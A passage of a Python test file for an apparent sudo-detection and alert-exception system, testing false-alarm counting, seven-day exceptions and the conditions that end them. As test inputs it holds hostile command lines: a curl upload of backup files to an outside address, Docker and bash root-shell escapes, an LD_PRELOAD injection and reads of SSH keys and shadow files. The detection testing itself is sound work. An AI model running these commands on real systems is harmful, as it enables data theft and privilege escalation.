    assert gx.motif_of(_line("PWD=/var/backups ; ENV=LD_PRELOAD=/srv/x.so ; USER=root ; ")) is None


def test_the_configs_sensitive_commands_too_and_an_unreadable_config_gives_no_motif(monkeypatch):
    cfg = SimpleNamespace(expected_sudo=SimpleNamespace(sensitive_commands=["/var/backups"]))
    monkeypatch.setattr("glorfindel.config.load_glorfindel_config", lambda *a, **k: cfg)
    assert gx.motif_of(_sudo()) is None
    monkeypatch.setattr("glorfindel.config.load_glorfindel_config", lambda *a, **k: 1 / 0)
    assert gx.motif_of(_sudo()) is None


def test_adm1s_list_still_holds_behind_the_allowlist():
    """`expected_sudo.sensitive`, a defense more: a listed program on a sensitive file has no motif."""
    from glorfindel.gate_allowlist import admitted
    for command in ("/usr/bin/cat /srv/.ssh/authorized_keys", "/usr/bin/cp /srv/x /srv/backup/sudoers",
                    "/usr/bin/cat /srv/backup/shadow"):
        assert admitted(command), command                 # admitted by the list: only ADM1's guard holds it
        assert gx.motif_of(_line(CRON, command)) is None, command


def test_only_the_shipped_sudo_reader_gives_a_motif_never_auditd_nor_a_clients_rule():
    auditd = _det("auditd-sensitive-root-command", "T1059.004",
                  row={"Syscall": ['type=SYSCALL msg=audit(1.0:1) auid=1000 euid=0 key="root_command"'],
                       "Execve": ['type=EXECVE msg=audit(1.0:1) argc=1 a0="tar"']})
    client = _det("client-sudo", row=_sudo()["raw_signal"]["first_result_row"])
    columns = _det(row={"LoginAccount": "svc", "AuditCommand": "/usr/bin/tar czf /var/backups/a-1.tgz"})
    other_emitter = _det(row={**_sudo()["raw_signal"]["first_result_row"], "ProcessName": "logger"})
    other_ttp = {**_sudo(), "ttp": "T1059.004"}
    non_ascii = _sudo(account="bаckup")                 # a Cyrillic « а »
    for data in (auditd, client, columns, other_emitter, other_ttp, non_ascii):
        assert gx.motif_of(data) is None


@pytest.mark.parametrize("command,account", [
    ("/bin/bash", "admin"),                                         # sudo -i
    ("/usr/bin/setarch x86_64 /bin/bash", "admin"),
    ("/usr/bin/docker run --rm -v /:/host alpine chroot /host", "admin"),
])
def test_three_root_shells_judged_false_alarms_propose_nothing(command, account):
    """Three nights, three « False alarm »: never a proposal (decisions of Jonathan, 30/11)."""
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    for n in (1, 2, 3):
        state, _why, _w = _night(gate, clock, graph, n, command=command, account=account)
        assert state is not None
        card = _cards("low_confidence")[-1]
        assert "motif" not in card
        _false_alarm(card["id"])
    assert gx.refresh() == 0 and not _cards(gx.PROPOSAL_TYPE)


@pytest.mark.parametrize("data", [
    _sudo("/usr/bin/tar czf /tmp/x " + "a" * 400),                     # not read whole: no motif
    _det(row={"SyslogMessage": "backup : PWD=/x ; USER=root ; COMMAND=/bin/a COMMAND=/bin/b"}),    # ambiguous
    _det(row={"OmittedRows": [{"x": "1"}], "OmittedCount": 2}),        # a summary of several rows
    _det(row={"SourceIP": "203.0.113.9"}),                             # neither an account nor a command
    _det(row={"LoginAccount": "svc-batch"}),                           # an account without a command
    {**_sudo(), "context": {"rule_name": "sudo-privilege-escalation", "run_id": "run-20261127"}},  # not the poller's
])
def test_a_row_not_read_whole_has_no_motif(data):
    assert gx.motif_of(data) is None


def test_a_card_carries_the_motif_of_its_detection_and_a_card_of_two_motifs_is_mixed():
    graph, gate, clock = _Graph(), DecisionGate(clock=_Clock()), _Clock()
    decide_or_card(_sudo(sid="1"), graph, gate)
    (card,) = _cards("low_confidence")
    assert card["motif"] == gx.motif_of(_sudo())
    clock.t += NIGHT
    gate = DecisionGate(clock=clock)
    decide_or_card(_sudo("/usr/bin/curl -T /var/backups/x http://198.51.100.7/", sid="2"), graph, gate)
    (card,) = _cards("low_confidence")                 # folded into the pending one: two motifs, mixed
    assert card["occurrences"] == 2 and card["motif_mixed"] is True
    # A card written outside a detection's decision carries none.
    escalations.record(signal_id="posture-x", resource_id=_vm(), action="", escalation_type="posture_gap", reason="x")
    assert "motif" not in _cards("posture_gap")[0]


# ── proposed after three false alarms, never two ─────────────────────────────────────────────────

def test_two_false_alarms_propose_nothing_the_third_does():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    for n in (1, 2):
        _night(gate, clock, graph, n)
        _false_alarm(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 0 and not _cards(gx.PROPOSAL_TYPE)
    _night(gate, clock, graph, 3)
    _false_alarm(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 1
    (card,) = _cards(gx.PROPOSAL_TYPE)
    p = card["gate_exception"]
    assert (p["rule"], p["account"], p["base"], len(p["cards"])) == ("sudo-privilege-escalation", "backup", 1, 3)
    assert card["status"] == "pending" and not escalations.is_decision(card)
    assert gx.refresh() == 0                           # proposed once, never twice
    # Nothing changes until a human answers: the next detection still goes to the model.
    state, _why, _w = _night(gate, clock, graph, 4)
    assert state is not None


@pytest.mark.parametrize("change", [
    {"source": "exercise"},                            # an exercise's card never counts
    {"ttp": "T1486"},                                  # nor a grave technique's
    {"severity": "critical"},                          # nor a compromise's
    {"motif_mixed": True},                             # nor a card of two motifs
])
def test_false_alarms_that_never_count(change):
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    lines = [json.loads(x) for x in escalations._STORE.read_text().splitlines()]
    escalations._STORE.write_text("".join(json.dumps({**e, **change}) + "\n" for e in lines))
    assert gx.refresh() == 0 and not _cards(gx.PROPOSAL_TYPE)


def test_a_wrong_of_another_cause_or_unsaid_is_no_false_alarm():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    for n in (1, 2, 3):
        _night(gate, clock, graph, n)
        escalations.set_verdict(_cards("low_confidence")[-1]["id"], "wrong")      # no cause
        escalations.resolve(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 0


# ── accepted, refused ─────────────────────────────────────────────────────────────────────────────

def test_accepted_it_sets_aside_the_motif_seven_days_counted_never_silent():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    _three_false_alarms(gate, clock, graph)
    t0 = datetime.now(timezone.utc)
    key = _accepted(now=t0)
    x = json.loads(gx.STORE.read_text())["exceptions"][key]
    assert gx._parse(x["expires_at"]) - gx._parse(x["accepted_at"]) == timedelta(days=7)
    seen, cards = len(graph.seen), len(escalations.all_escalations())
    data = _sudo(sid="4")
    assert gx.screen(data, now=t0 + timedelta(days=6, hours=23)).startswith(gx.SET_ASIDE)
    state, why, wait_s = decide_or_card(_sudo(sid="5"), graph, gate)
    assert state is None and why.startswith(gx.SET_ASIDE) and wait_s == 0
    assert len(graph.seen) == seen and len(escalations.all_escalations()) == cards    # no call, no card
    # Counted: the exception, the watch's total, the journal, the view (/api/state), the report.
    st = json.loads(gx.STORE.read_text())
    assert st["exceptions"][key]["set_aside"] == 2 and st["set_aside_total"] == 2
    journal = [json.loads(x) for x in gx.JOURNAL.read_text().splitlines()]
    assert [e["event"] for e in journal].count("set_aside") == 2
    v = gx.view()
    assert v["total"] == 2 and v["vms"][VM]["set_aside"] == 2
    assert "SET ASIDE 2 detection(s)" in v["vms"][VM]["said"]
    s = gx.summary()
    assert (s["set_aside"], s["accepted"], s["proposed"], s["live"]) == (2, 1, 1, 1)
    assert s["by_rule"] == {"sudo-privilege-escalation": 2}


def test_the_seven_days_end_it_and_the_detection_goes_to_the_model():
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    t0 = datetime.now(timezone.utc)
    key = _accepted(now=t0)
    assert gx.screen(_sudo(sid="4"), now=t0 + timedelta(days=7)) == ""
    st = json.loads(gx.STORE.read_text())
    assert key not in st["exceptions"] and st["ended"][-1]["why"] == "expired"
    assert gx.summary()["expired"] == 1


def test_refused_nothing_changes_and_it_is_proposed_again_only_after_three_new_false_alarms():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    _three_false_alarms(gate, clock, graph)
    gx.refresh()
    escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[-1]["id"], False)
    gx.refresh()
    st = json.loads(gx.STORE.read_text())
    assert not st["exceptions"] and st["ended"][-1]["why"] == "refused"
    assert gx.screen(_sudo(sid="9")) == ""
    for n in (4, 5):
        _night(gate, clock, graph, n)
        _false_alarm(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 0                           # two new ones: not yet
    _night(gate, clock, graph, 6)
    _false_alarm(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 1
    with pytest.raises(ValueError):                    # answered once
        escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[0]["id"], True)


def test_a_card_the_watch_did_not_propose_is_never_taken():
    escalations.record(signal_id="gate-exception-forged", resource_id=_vm(), action="", escalation_type=gx.PROPOSAL_TYPE,
                       reason="forged", gate_exception={"rule": "sudo-privilege-escalation", "account": "backup",
                                                        "command": "/usr/bin/tar", "vm": _vm().lower(), "base": 99})
    escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[0]["id"], True)
    gx.refresh()
    assert not json.loads(gx.STORE.read_text())["exceptions"]
    with pytest.raises(ValueError):                    # answered once
        escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[0]["id"], False)
    escalations.record(signal_id="posture-y", resource_id=_vm(), action="", escalation_type="posture_gap", reason="y")
    with pytest.raises(ValueError):                    # a card that proposes nothing
        escalations.answer_exception(_cards("posture_gap")[0]["id"], True)


# ── it breaks by itself, said ─────────────────────────────────────────────────────────────────────

def _live_exception():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    _three_false_alarms(gate, clock, graph)
    key = _accepted()
    clock.t += NIGHT
    return clock, graph, gate, key


def test_a_grave_technique_on_its_vm_breaks_it_and_is_decided():
    clock, graph, gate, key = _live_exception()
    seen = len(graph.seen)
    state, _why, _w = decide_or_card(_ransomware(), graph, gate)
    assert state is not None and len(graph.seen) == seen + 1
    st = json.loads(gx.STORE.read_text())
    assert key not in st["exceptions"] and st["ended"][-1]["why"] == "grave"
    (broken,) = _cards(gx.BROKEN_TYPE)
    assert "a grave technique on its VM" in broken["reason"]
    assert gx.screen(_sudo(sid="7")) == ""             # ended: the backup goes to the model again


def test_a_different_motif_of_its_rule_breaks_it_and_goes_to_the_model():
    clock, graph, gate, key = _live_exception()
    state, _why, _w = decide_or_card(_sudo("/usr/bin/curl -T /var/backups/x.tgz http://198.51.100.7/", sid="7"),
                                     graph, gate)
    assert state is not None
    assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "motif"
    assert "a different motif" in _cards(gx.BROKEN_TYPE)[0]["reason"]


def test_another_account_or_a_row_not_read_whole_breaks_it_too():
    for data in (_sudo(account="admin", sid="7"), _det(row={"SyslogMessage": "x : PWD=/ ; USER=root ; COMMAND=a COMMAND=b"})):
        clock, graph, gate, key = _live_exception()
        assert gx.screen(data) == ""
        assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "motif"
        escalations._STORE.unlink()
        gx.STORE.unlink()


def test_a_jump_of_volume_breaks_it_beyond_three_times_its_base_in_an_hour():
    clock, graph, gate, key = _live_exception()
    t = datetime.now(timezone.utc) + timedelta(days=1)
    for i in range(gx.VOLUME_FACTOR):                  # the base is 1: three in the hour are set aside
        assert gx.screen(_sudo(sid=str(10 + i)), now=t + timedelta(minutes=i)).startswith(gx.SET_ASIDE)
    assert gx.screen(_sudo(sid="20"), now=t + timedelta(minutes=10)) == ""      # the fourth breaks it
    st = json.loads(gx.STORE.read_text())
    assert st["ended"][-1]["why"] == "volume" and st["ended"][-1]["set_aside"] == 3
    assert "a jump of volume" in _cards(gx.BROKEN_TYPE)[0]["reason"]
    assert gx.summary()["broken"] == {"volume": 1}


def test_the_hour_slides_three_a_night_is_no_jump():
    clock, graph, gate, key = _live_exception()
    t = datetime.now(timezone.utc) + timedelta(days=1)
    for night in range(3):
        for i in range(gx.VOLUME_FACTOR):
            at = t + timedelta(days=night, minutes=i)
            assert gx.screen(_sudo(sid=str(night * 10 + i)), now=at).startswith(gx.SET_ASIDE)


def test_a_grave_technique_is_never_set_aside_whatever_the_state_says():
    """A state that excepts the very row of a grave detection: it still goes on, and breaks the VM's exceptions."""
    rid = _vm().lower()
    motif = gx.motif_of(_sudo())
    data = _sudo(severity="critical")                   # the backup's very row, critical: its motif the job's
    assert gx.motif_of(data) == motif                   # only the gravity's guard holds it
    now = datetime.now(timezone.utc)
    x = {**motif, "vm": rid, "base": 99, "recent": [], "set_aside": 0, "accepted_at": now.isoformat(),
         "expires_at": (now + timedelta(days=7)).isoformat()}
    state = {**gx._fresh(now), "exceptions": {gx.key_of(rid, motif): x}}
    gx._save(state)
    assert gx.screen(data) == ""
    assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "grave"


def test_an_exercise_detection_is_never_set_aside(monkeypatch):
    clock, graph, gate, key = _live_exception()
    monkeypatch.setattr(dq, "_source", lambda data: "exercise")
    assert gx.screen(_sudo(sid="7")) == ""
    assert key in json.loads(gx.STORE.read_text())["exceptions"]       # nor broken: the same motif


def test_the_watch_pass_runs_every_minute_and_says_its_lines(monkeypatch):
    from glorfindel.watch.local_reads import LocalReads
    said, seen = [], []
    hk = SimpleNamespace(dry_run=False, _say_channel=said.append)
    monkeypatch.setattr(gx, "refresh", lambda **kw: (seen.append(kw["dry_run"]), kw["say"]("x")))
    LocalReads._gate_exceptions(hk)
    assert seen == [False] and said == ["Exceptions : x"]
    assert gx.refresh.__name__ == "<lambda>" and gx.SET_ASIDE == "set aside by the exception"


# ── an unreadable state, two processes ────────────────────────────────────────────────────────────

def test_an_unreadable_state_sets_nothing_aside_is_never_rewritten_and_is_said(caplog):
    clock, graph, gate, key = _live_exception()
    gx.STORE.write_text("{ not json")
    state, _why, _w = decide_or_card(_sudo(sid="7"), graph, gate)
    assert state is not None                            # to the model
    assert gx.refresh() == 0
    assert gx.STORE.read_text() == "{ not json"         # kept as it is, for a human
    assert "unreadable" in gx.view()["error"] and "unreadable" in gx.summary()["error"]
    assert any("unreadable" in r.getMessage() for r in caplog.records)


_WORKER = textwrap.dedent("""
    import json, sys
    from datetime import datetime, timedelta, timezone
    from pathlib import Path
    from glorfindel import gate_exceptions as gx
    gx.STORE, gx.JOURNAL = Path(sys.argv[1]), Path(sys.argv[2])
    data = json.loads(sys.argv[3])
    now = datetime.fromisoformat(sys.argv[4])
    for i in range(int(sys.argv[5])):
        assert gx.screen(data, now=now + timedelta(seconds=i), dry_run=True).startswith(gx.SET_ASIDE)
""")


@pytest.mark.skipif(sys.platform == "win32", reason="flock: POSIX only")
def test_two_processes_lose_no_count():
    now = datetime.now(timezone.utc)
    motif = gx.motif_of(_sudo())
    x = {**motif, "vm": _vm().lower(), "base": 1000, "recent": [], "set_aside": 0, "accepted_at": now.isoformat(),
         "expires_at": (now + timedelta(days=7)).isoformat()}
    gx._save({**gx._fresh(now), "exceptions": {gx.key_of(_vm(), motif): x}})
    env = {**os.environ, "PYTHONPATH": str(Path(__file__).resolve().parents[2])}
    procs = [subprocess.Popen([sys.executable, "-c", _WORKER, str(gx.STORE), str(gx.JOURNAL), json.dumps(_sudo()),
                               now.isoformat(), "15"], env=env) for _ in range(2)]
    for p in procs:
        assert p.wait(timeout=120) == 0
    st = json.loads(gx.STORE.read_text())
    assert st["set_aside_total"] == 30 and next(iter(st["exceptions"].values()))["set_aside"] == 30
    assert len(gx.JOURNAL.read_text().splitlines()) == 30


# ── the first real case: the scheduled backup of a bench VM ──────────────────────────────────────

def test_the_bench_backup_three_false_alarms_proposed_accepted_its_term_then_a_jump_of_volume():
    """The cron of a bench VM that makes its backup each night under sudo (seen at the run of 29/11): three
    nights, three cards judged « False alarm »; the proposal; accepted; the next nights set aside, counted;
    the seven days over, the backup goes to the model again; three new false alarms, a new proposal, accepted;
    then a burst of the same command in an hour breaks it, said."""
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    _three_false_alarms(gate, clock, graph)
    assert gx.refresh() == 1
    proposal = _cards(gx.PROPOSAL_TYPE)[0]
    assert "seven days" in proposal["reason"] and "Never a grave technique" in proposal["reason"]
    # Exactly what will be set aside — two nights of different dates are one line — and when the three were seen.
    line = "backup : PWD=/var/backups ; USER=root ; COMMAND=/usr/bin/tar czf /var/backups/vm-example-01-<date>.tgz /srv/data"
    assert f'"{line}"' in proposal["reason"] and proposal["gate_exception"]["line"] == line
    assert len(proposal["gate_exception"]["seen"]) == 3 and proposal["reason"].count(" UTC") >= 3
    assert "another command" in proposal["reason"] and "another account" in proposal["reason"]
    assert "a terminal" in proposal["reason"] and "a script" in proposal["reason"]
    escalations.answer_exception(proposal["id"], True)
    gx.refresh()
    for n in (4, 5):
        state, why, _w = _night(gate, clock, graph, n)
        assert state is None and why.startswith(gx.SET_ASIDE)
    assert gx.view()["vms"][VM]["set_aside"] == 2
    # The term: seven days later (its date moved back here), the exception is over — the watch's pass ends it.
    st = json.loads(gx.STORE.read_text())
    (key,) = st["exceptions"]
    x = st["exceptions"][key]
    assert gx._parse(x["expires_at"]) - gx._parse(x["accepted_at"]) == timedelta(days=7)
    x["expires_at"] = (datetime.now(timezone.utc) - timedelta(seconds=1)).isoformat()
    gx._save(st)
    gx.refresh()
    assert not json.loads(gx.STORE.read_text())["exceptions"]
    state, _why, _w = _night(gate, clock, graph, 6)
    assert state is not None                                         # to the model again
    escalations.resolve(_cards("low_confidence")[-1]["id"])          # seen, not judged
    _three_false_alarms(gate, clock, graph, start=7)
    assert gx.refresh() == 1
    escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[-1]["id"], True)
    gx.refresh()
    t = datetime.now(timezone.utc)
    for i in range(3):
        assert gx.screen(_sudo(sid=str(30 + i)), now=t + timedelta(minutes=i)).startswith(gx.SET_ASIDE)
    clock.t += NIGHT
    state, _why, _w = decide_or_card(_sudo(sid="40"), graph, gate)
    assert state is not None                                         # the fourth in the hour: to the model
    assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "volume"
    assert len(_cards(gx.BROKEN_TYPE)) == 1
    s = gx.summary()
    assert (s["proposed"], s["accepted"], s["expired"], s["broken"], s["set_aside"]) == (2, 2, 1, {"volume": 1}, 5)


# ── the surfaces: the console, the report, the CLI ───────────────────────────────────────────────

def test_the_console_says_the_count_and_answers_the_card(monkeypatch):
    pytest.importorskip("fastapi")
    pytest.importorskip("httpx")
    from .console_client import console
    monkeypatch.delenv("GLORFINDEL_WARROOM_TOKEN", raising=False)
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    gx.refresh()
    client = console()
    card = _cards(gx.PROPOSAL_TYPE)[0]
    assert client.post(f"/api/escalations/{card['id']}/exception", json={"answer": "maybe"}).json()["error"]
    answered = client.post(f"/api/escalations/{card['id']}/exception", json={"answer": "accept"}).json()
    assert answered.get("ok"), answered
    gx.refresh()
    gx.screen(_sudo(sid="8"))
    gate = client.get("/api/state").json()["gate"]
    assert gate["total"] == 1 and gate["vms"][VM]["set_aside"] == 1
    js = (Path(__file__).resolve().parents[2] / "eregion_console/static/glorfindel.js").read_text()
    assert "${_setAsideBand(resource_id)}" in js and "'gate_exception_proposed', 'gate_exception_broken']" in js


def test_the_report_and_the_cli_say_it():
    from click.testing import CliRunner
    from glorfindel.cli import cli
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    gx.refresh()
    card = _cards(gx.PROPOSAL_TYPE)[0]
    runner = CliRunner()
    out = runner.invoke(cli, ["exception", "accept", card["id"][:8]])
    assert out.exit_code == 0, out.output
    assert runner.invoke(cli, ["exception", "accept", card["id"][:8]]).exit_code != 0       # once
    gx.refresh()
    gx.screen(_sudo(sid="8"))
    out = runner.invoke(cli, ["report", "--since", "all"])
    assert out.exit_code == 0, out.output
    assert "Set aside by an accepted exception (PRT3): 1" in out.output
    out = runner.invoke(cli, ["report", "--since", "all", "--json"])
    assert json.loads(out.output)["gate"]["set_aside"] == 1
    listed = runner.invoke(cli, ["exception", "list"])
    assert listed.exit_code == 0 and "SET ASIDE 1" in listed.output


# ── the review of PRT3: the fixes ─────────────────────────────────────────────────────────────────

def test_a_card_folded_outside_a_decision_in_flight_is_mixed():
    """A queue full (`_left`) writes its card outside `in_flight`: what it folds is not read — never one motif."""
    graph, gate = _Graph(), DecisionGate(clock=_Clock())
    decide_or_card(_sudo(sid="1"), graph, gate)
    assert "motif_mixed" not in _cards("low_confidence")[0]
    escalations.record(signal_id="x", resource_id=_vm(), action="", escalation_type="low_confidence", reason="x")
    (card,) = _cards("low_confidence")
    assert card["occurrences"] == 2 and card["motif_mixed"] is True


def test_a_refusal_is_never_forgotten_after_fifty_other_ends():
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    gx.refresh()
    escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[-1]["id"], False)
    gx.refresh()
    st = json.loads(gx.STORE.read_text())
    now = datetime.now(timezone.utc)
    for i in range(gx.ENDED_KEPT + 5):
        gx._end(st, f"other-{i}", "expired", now)
    gx._save(st)
    assert all(x["key"].startswith("other-") for x in json.loads(gx.STORE.read_text())["ended"])
    assert gx.refresh() == 0 and len(_cards(gx.PROPOSAL_TYPE)) == 1


def test_a_proposal_closed_without_an_answer_is_a_refusal_said_and_listed_with_its_card():
    from click.testing import CliRunner
    from glorfindel.cli import cli
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    gx.refresh()
    card = _cards(gx.PROPOSAL_TYPE)[0]
    listed = CliRunner().invoke(cli, ["exception", "list"])
    assert listed.exit_code == 0 and f"card {card['id'][:8]}" in listed.output
    escalations.resolve(card["id"])                    # acknowledged, never answered
    said: list = []
    gx.refresh(say=said.append)
    st = json.loads(gx.STORE.read_text())
    assert not st["exceptions"] and not st["proposals"] and st["ended"][-1]["why"] == "closed"
    assert any("without an answer" in x for x in said)
    journal = [json.loads(x) for x in gx.JOURNAL.read_text().splitlines()]
    assert journal[-1]["event"] == "refused" and journal[-1]["why"] == "closed without an answer"
    assert gx.refresh() == 0                           # three new false alarms needed


def test_a_grave_technique_of_the_control_plane_breaks_the_vms_exceptions_and_sets_nothing_aside():
    clock, graph, gate, key = _live_exception()
    plane = {**_ransomware(), "context": {**_ransomware()["context"], "plane": "control"}}
    assert not dq.calls_model(plane)
    assert gx.screen(plane) == ""
    assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "grave"
    low_plane = {**_sudo(sid="8"), "context": {**_sudo()["context"], "plane": "control"}}
    _live_exception()
    assert gx.screen(low_plane) == ""                  # an ordinary of the control plane: neither set aside nor breaks


def test_the_base_is_the_lowest_hourly_rate_of_the_false_alarms():
    t = datetime(2026, 11, 20, 2, tzinfo=timezone.utc)
    week = {"occurrences": 7, "first_seen": t.isoformat(), "last_seen": (t + timedelta(days=6)).isoformat()}
    burst = {"occurrences": 3, "first_seen": t.isoformat(), "last_seen": (t + timedelta(minutes=10)).isoformat()}
    hours = {"occurrences": 12, "first_seen": t.isoformat(), "last_seen": (t + timedelta(hours=4)).isoformat()}
    assert (gx.hourly(week), gx.hourly(burst), gx.hourly(hours)) == (1, 3, 3)
    assert gx.hourly({"occurrences": 5}) == 1          # unreadable: the safe side
    # Proposed on such cards: the lowest rate is the base.
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    lines = [json.loads(x) for x in escalations._STORE.read_text().splitlines()]
    for e in lines:
        if e.get("escalation_type") == "low_confidence":
            e.update(week)
    escalations._STORE.write_text("".join(json.dumps(e) + "\n" for e in lines))
    gx.refresh()
    assert _cards(gx.PROPOSAL_TYPE)[0]["gate_exception"]["base"] == 1


def test_the_view_is_by_the_vms_full_id_and_the_live_count_leaves_the_expired_out():
    now = datetime.now(timezone.utc)
    other = _vm("vm-example-01").replace("rg-example", "rg-other").lower()
    motif = gx.motif_of(_sudo())
    live = {**motif, "vm": VM, "base": 1, "recent": [], "set_aside": 2, "accepted_at": now.isoformat(),
            "expires_at": (now + timedelta(days=1)).isoformat()}
    gone = {**live, "vm": other, "expires_at": (now - timedelta(seconds=1)).isoformat()}
    gx._save({**gx._fresh(now), "exceptions": {"a": live, "b": gone}})
    v = gx.view()
    assert list(v["vms"]) == [VM] and v["vms"][VM]["name"] == "vm-example-01"
    assert gx.summary()["live"] == 1


def test_a_late_waiter_keeps_its_age_the_120_s_hold_even_when_it_comes_back_late():
    """A waiting one not back in time no longer holds the others, but keeps its arrival and its age (review)."""
    clock = _Clock()
    gate = DecisionGate(clock=clock, per_min=1, low_per_min=0)
    fill = _ransomware(vm=_vm("vm-fill"))
    _kind, _why, ticket = gate.admit(fill, order=(1, 0))
    old, newer = _ransomware(vm=_vm("vm-web-03")), _ransomware(vm=_vm("vm-db-prod"))
    assert gate.admit(old, order=(1, 0))[0] == "wait"
    clock.t += dq.IN_FLIGHT_RECHECK_S + dq.ORDER_STALE_S + 10              # back late: stale meanwhile
    gate.spent(fill, {"signal": fill}, ticket)
    other = _ransomware(vm=_vm("vm-web-04"))
    kind, _why, ticket = gate.admit(other, order=(1, 0))
    assert kind == ""                                  # the stale one held it not: the room taken meanwhile
    assert gate.admit(old, order=(1, 0))[0] == "wait"  # back late
    clock.t = 1000 + dq.ORDER_AGE_S
    assert gate.admit(old, order=(1, 0))[0] == "wait"
    assert gate.admit(newer, order=(0, 0))[0] == "wait"
    gate.spent(other, {"signal": other}, ticket)
    assert gate.admit(newer, order=(0, 0))[0] == "order"
    assert gate.admit(old, order=(1, 0))[0] == ""


def test_the_report_counts_by_the_vms_full_id_two_vms_of_one_name_apart():
    now = datetime.now(timezone.utc)
    a = _vm("vm-same").lower()
    b = a.replace("rg-example", "rg-other")
    motif = gx.motif_of(_sudo())
    live = {**motif, "base": 100, "recent": [], "set_aside": 0, "accepted_at": now.isoformat(),
            "expires_at": (now + timedelta(days=1)).isoformat()}
    gx._save({**gx._fresh(now), "exceptions": {gx.key_of(a, motif): {**live, "vm": a},
                                               gx.key_of(b, motif): {**live, "vm": b}}})
    for vm, sid in ((a, "7"), (b, "8"), (b, "9")):
        assert gx.screen(_sudo(sid=sid, vm=vm)).startswith(gx.SET_ASIDE)
    assert gx.summary()["by_vm"] == {a: 1, b: 2}


@pytest.mark.parametrize("tree", ["/etc", "/usr", "/boot", "/var/lib/waagent", "/var/mail", "/var/spool",
                                  "/bin", "/sbin", "/lib", "/lib32", "/lib64", "/libx32",
                                  "/var/lib/dpkg", "/var/lib/polkit-1", "/var/log"])
def test_the_systems_own_trees_are_refused_as_a_source_and_as_a_destination(tree, monkeypatch):
    """The review of PRT3 (tour 4): its configuration, its secrets, its programs — neither read nor written."""
    from glorfindel.gate_allowlist import admitted, allowed_path
    assert not allowed_path(f"{tree}/x") and not allowed_path(tree)
    assert not admitted(f"/usr/bin/cp {tree}/x /srv/x") and not admitted(f"/usr/bin/cp /srv/x {tree}/x")
    assert allowed_path("/srv/data") and allowed_path("/var/backups/a.tgz")       # the bench's job stays
    # The second barrier: a root declared, or mounted, under a tree of the system is refused all the same.
    import glorfindel.gate_allowlist as allowlist
    monkeypatch.setattr(allowlist, "ALLOWED_ROOTS", allowlist.ALLOWED_ROOTS + (tree,))
    assert not allowed_path(f"{tree}/x") and not admitted(f"/usr/bin/cp /srv/x {tree}/x")


def test_journalctl_vacuum_from_an_allowed_pwd_has_a_motif_three_false_alarms_propose():
    """The bench's command, `sudo journalctl --vacuum-time=14d` by cron, without a terminal — **on the hypothesis of
    an allowed PWD** (`_sudo`: `PWD=/var/backups`), not the bench's real line (its PWD is under /home: the next test).
    Under its narrow form and above its floor, ADM1's « logs » no longer holds it for the motif (PRT3c, Jonathan
    30/11, « forme étroite + plancher »): three « False alarm » propose an exception on its exact line."""
    from glorfindel.gate_allowlist import PROGRAMS, admitted
    bench = "/usr/bin/journalctl --vacuum-time=14d"
    assert "journalctl" in PROGRAMS and admitted(bench)
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    for n in (1, 2, 3):
        state, _why, _w = _night(gate, clock, graph, n, command=bench)
        assert state is not None and _cards("low_confidence")[-1]["motif"]["command"] == bench
        _false_alarm(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 1
    (card,) = _cards(gx.PROPOSAL_TYPE)
    assert card["gate_exception"]["command"] == bench and len(card["gate_exception"]["cards"]) == 3


def test_the_benchs_real_journalctl_line_from_the_admins_cron_stays_a_card_by_its_pwd():
    """The bench's real line (/etc/cron.d/eregion-workload, the admin's account): cron starts in the account's
    home, so sudo writes `PWD=/home/<admin>` — a PWD under /home never has a motif (PRT3's limit, kept: widening it
    is another decision). The same command from an allowed PWD has one. The bench's client layer (WL1) sets it aside."""
    bench = "/usr/bin/journalctl --vacuum-time=14d"
    assert gx.motif_of(_line("PWD=/home/admin ; USER=root ; ", bench, account="admin")) is None
    assert gx.motif_of(_line("PWD=/srv ; USER=root ; ", bench, account="admin")) is not None


@pytest.mark.parametrize("command", [
    "/usr/bin/journalctl --vacuum-time=14d", "/bin/journalctl --vacuum-time=14d", "/usr/bin/journalctl --vacuum-time=1d",
    "/usr/bin/journalctl --vacuum-time=24h", "/usr/bin/journalctl --vacuum-time=1440min", "/usr/bin/journalctl --vacuum-time=2w",
    "/usr/bin/journalctl --vacuum-time=1M", "/usr/bin/journalctl --vacuum-time=1y", "/usr/bin/journalctl --vacuum-time=86400s",
    "/usr/bin/journalctl --vacuum-time=14days", "/usr/bin/journalctl --vacuum-size=10M", "/usr/bin/journalctl --vacuum-size=10240K",
    "/usr/bin/journalctl --vacuum-size=1G", "/usr/bin/journalctl --vacuum-files=2", "/usr/bin/journalctl --vacuum-files=5",
